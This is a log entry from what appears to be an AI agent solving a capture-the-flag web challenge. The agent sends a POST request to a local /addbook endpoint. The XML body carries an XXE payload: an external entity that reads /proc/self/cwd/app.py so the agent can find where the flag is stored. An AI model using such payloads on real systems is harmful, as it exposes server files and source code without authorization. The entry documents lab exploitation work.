# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"通过 XXE 读取应用源码定位 flag 位置","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"xml":"\u003c?xml version=\"1.0\"?\u003e\u003c!DOCTYPE Book [\u003c!ENTITY xxe SYSTEM \"file:///proc/self/cwd/app.py\"\u003e]\u003e\u003cBook\u003e\u003cTitle\u003e\u0026xxe;\u003c/Title\u003e\u003cISBN\u003e123-4567890123\u003c/ISBN\u003e\u003cEditor\u003eE\u003c/Editor\u003e\u003cPublisher\u003eP\u003c/Publisher\u003e\u003cChapters\u003e\u003cChapter id=\"1\"\u003e\u003cTitle\u003eT\u003c/Title\u003e\u003cAuthor\u003eA\u003c/Author\u003e\u003cPages\u003e1\u003c/Pages\u003e\u003cContact\u003ea@b.c\u003c/Contact\u003e\u003c/Chapter\u003e\u003c/Chapters\u003e\u003c/Book\u003e"},"method":"POST","url":"http://127.0.0.1:5000/addbook"},"identifier":"xxe_read_app_py"}
```

